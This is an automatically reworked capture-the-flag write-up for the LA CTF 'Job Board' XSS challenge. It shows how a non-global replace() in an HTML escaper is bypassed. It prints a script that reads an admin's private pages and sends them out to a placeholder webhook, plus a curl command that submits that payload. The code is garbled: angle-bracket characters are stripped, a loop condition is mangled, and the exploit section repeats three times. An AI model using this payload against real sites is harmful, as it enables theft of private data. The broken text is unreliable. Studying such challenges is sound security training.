# Job Board Writeup - LA CTF 2025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C7C3C789F14437AB`
> Repository: hax1ng/LACTF2026
> Original path: web/job_board/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/job_board/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

I heard you were looking for a job. Too bad the one that gives you the secret flag is private. We're given a job board website and an admin bot. The hint tells us there's a "private" job that contains the flag, but we can't see it. Classic XSS challenge setup - we need to trick the admin into leaking the flag to us.

## Concept

I heard you were looking for a job. Too bad the one that gives you the secret flag is private. We're given a job board website and an admin bot. The hint tells us there's a "private" job that contains the flag, but we can't see it. Classic XSS challenge setup - we need to trick the admin into leaking the flag to us.

## Objective

Reproduce the documented solution for Job Board Writeup - LA CTF 2025 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the Bug
- The Exploit
- The Exploit (command 2)
- The Exploit (command 3)

## Tools

curl

## Phases

### analysis: Finding the Bug

Looking at the source code, there's a function called htmlEscape() that's supposed to prevent XSS: Looks safe right? WRONG. Here's the thing about JavaScript's String.replace() - when you use a string as the first argument (not a regex), it only replaces the first occurrence. So if your input is alert(1): 1. First < becomes &lt; 2. But the second < stays as <! Result: &lt;alert(1) - our script tag is unescaped!

```javascript
function htmlEscape(s, quote=true) {
  s = s.replace("&", "&amp;");
  s = s.replace("", "&gt;");
  if (quote) {
    s = s.replace('"', "&quot;");
    s = s.replace('\'', "&#x27;");
  }
  return s;
}
```

### exploitation: The Exploit

To bypass all the escaping, we just need to "sacrifice" the first occurrence of each special character. Our payload prefix is: This consumes: First → &gt; First " → &quot; First ' → &#x27; Everything after that is unescaped. So we can inject: And it becomes: The browser renders the escaped chars as text, but executes our script tag!

Documented artifact:
<>"'

### exploitation: The Exploit (command 2)

To bypass all the escaping, we just need to "sacrifice" the first occurrence of each special character. Our payload prefix is: This consumes: First → &gt; First " → &quot; First ' → &#x27; Everything after that is unescaped. So we can inject: And it becomes: The browser renders the escaped chars as text, but executes our script tag!

Documented artifact:
<>"'...our evil code...

### exploitation: The Exploit (command 3)

To bypass all the escaping, we just need to "sacrifice" the first occurrence of each special character. Our payload prefix is: This consumes: First → &gt; First " → &quot; First ' → &#x27; Everything after that is unescaped. So we can inject: And it becomes: The browser renders the escaped chars as text, but executes our script tag!

Documented artifact:
&lt;&gt;&quot;&#x27;...our evil code...

### flag_recovery: Stealing the Flag

Now we need to write JavaScript that: 1. Fetches the homepage / (which shows private jobs when logged in as admin) 2. Finds all job links 3. Fetches each job page 4. Sends us the one containing the flag Here's the payload: We use new Image().src for exfiltration because it bypasses CORS restrictions (unlike fetch()).

```javascript
<>"'
var x=new XMLHttpRequest();
x.open("GET","/",false);
x.send();
var jobs=x.responseText.match(/job\/[a-f0-9-]+/g);
for(var i=0;i-1){
    new Image().src="https://YOUR-WEBHOOK-URL?f="+encodeURIComponent(y.responseText);
  }
}
```

**Expected:** shows private jobs when logged in as admin) 2.

### analysis: Putting It Together

1. Set up a webhook at https://webhook.site to receive the flag 2. Submit a malicious job application: 3. Get the application URL from the response (something like /application/uuid-here) 4. Send it to the admin bot at https://admin-bot.lac.tf/job-board 5. Check your webhook - the flag arrives in the f parameter!

```bash
curl -X POST "https://job-board.chall.lac.tf/application/25f567fd-ef63-42c5-9044-6f81a5bc6b0f" \
  -d "name=Hacker" \
  -d "email=hacker@test.com" \
  --data-urlencode "why=<>\"'var x=new XMLHttpRequest();x.open('GET','/',false);x.send();var jobs=x.responseText.match(/job\/[a-f0-9-]+/g);for(var i=0;i-1){new Image().src='https://YOUR-WEBHOOK?f='+encodeURIComponent(y.responseText);}}"
```

### analysis: Lessons Learned

If you're escaping HTML in JavaScript, always use regex with the global flag: Or better yet, use a well-tested library instead of rolling your own sanitization.

```javascript
s = s.replace(/&/g, "&amp;");  // Note the /g flag!
s = s.replace(//g, "&gt;");
```

## Lessons Learned

- If you're escaping HTML in JavaScript, always use regex with the global flag: Or better yet, use a well-tested library instead of rolling your own sanitization.

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/job_board/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/job_board/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
